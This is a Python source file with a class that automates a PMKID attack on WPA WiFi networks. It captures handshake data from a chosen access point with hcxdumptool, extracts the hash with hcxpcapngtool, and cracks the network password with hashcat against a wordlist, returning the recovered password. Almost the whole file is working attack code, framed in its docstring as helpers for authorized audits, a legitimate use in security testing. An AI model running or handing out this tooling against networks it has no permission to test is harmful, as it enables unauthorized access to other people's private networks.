"""PMKID capture/extract/crack helpers for authorized WiFi audits."""

from __future__ import annotations

import shutil
import subprocess
import time
from pathlib import Path
from typing import Callable, Optional


class PMKIDAttacker:
    def __init__(self, interface: str, bssid: str, output_dir: str = "output/pmkid"):
        self.interface = interface
        self.bssid = bssid.lower()
        self.output_dir = Path(output_dir)
        self.output_dir.mkdir(parents=True, exist_ok=True)

    def _stem(self) -> Path:
        safe = self.bssid.replace(":", "")
        return self.output_dir / f"pmkid_{safe}_{int(time.time())}"

    def build_capture_command(self, pcapng_path: str) -> list[str]:
        return [
            "hcxdumptool",
            "-i", self.interface,
            "-o", pcapng_path,
            f"--filterlist_ap={self.bssid}",
            "--enable_status=3",
        ]

    def capture(self, timeout: int = 60, on_output: Optional[Callable[[str], None]] = None) -> str:
        if not shutil.which("hcxdumptool"):
            raise RuntimeError("hcxdumptool not found. Install hcxtools/hcxdumptool.")
        out = str(self._stem().with_suffix(".pcapng"))
        proc = subprocess.Popen(
            self.build_capture_command(out),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        try:
            deadline = time.time() + timeout
            while proc.poll() is None and time.time() < deadline:
                line = proc.stdout.readline() if proc.stdout else ""
                if line and on_output:
                    on_output(line.rstrip())
                time.sleep(0.05)
        finally:
            if proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    proc.kill()
        return out

    def build_extract_command(self, pcapng_path: str, hash_file: str) -> list[str]:
        return ["hcxpcapngtool", pcapng_path, "-o", hash_file]

    def extract_hash(self, pcapng_path: str) -> str:
        if not shutil.which("hcxpcapngtool"):
            raise RuntimeError("hcxpcapngtool not found. Install hcxtools.")
        hash_file = str(Path(pcapng_path).with_suffix(".22000.hash"))
        subprocess.run(self.build_extract_command(pcapng_path, hash_file), check=True)
        if not Path(hash_file).exists() or not Path(hash_file).read_text(errors="ignore").strip():
            legacy = str(Path(pcapng_path).with_suffix(".16800.hash"))
            subprocess.run(["hcxpcapngtool", pcapng_path, "-k", legacy], check=False)
            return legacy
        return hash_file

    def build_crack_command(self, hash_file: str, wordlist: str, mode: str = "22000") -> list[str]:
        return ["hashcat", "-m", mode, hash_file, wordlist, "--force"]

    def crack(
        self,
        hash_file: str,
        wordlist: str,
        on_output: Optional[Callable[[str], None]] = None,
    ) -> Optional[str]:
        if not shutil.which("hashcat"):
            raise RuntimeError("hashcat not found.")
        mode = "16800" if "16800" in Path(hash_file).name else "22000"
        proc = subprocess.Popen(
            self.build_crack_command(hash_file, wordlist, mode),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        for line in proc.stdout or []:
            if on_output:
                on_output(line.rstrip())
        proc.wait()
        shown = subprocess.run(
            ["hashcat", "-m", mode, hash_file, wordlist, "--show"],
            capture_output=True,
            text=True,
        )
        return parse_hashcat_password(shown.stdout)


def parse_hashcat_password(output: str) -> Optional[str]:
    for line in output.splitlines():
        if ":" in line:
            pwd = line.rsplit(":", 1)[-1].strip()
            if pwd:
                return pwd
    return None
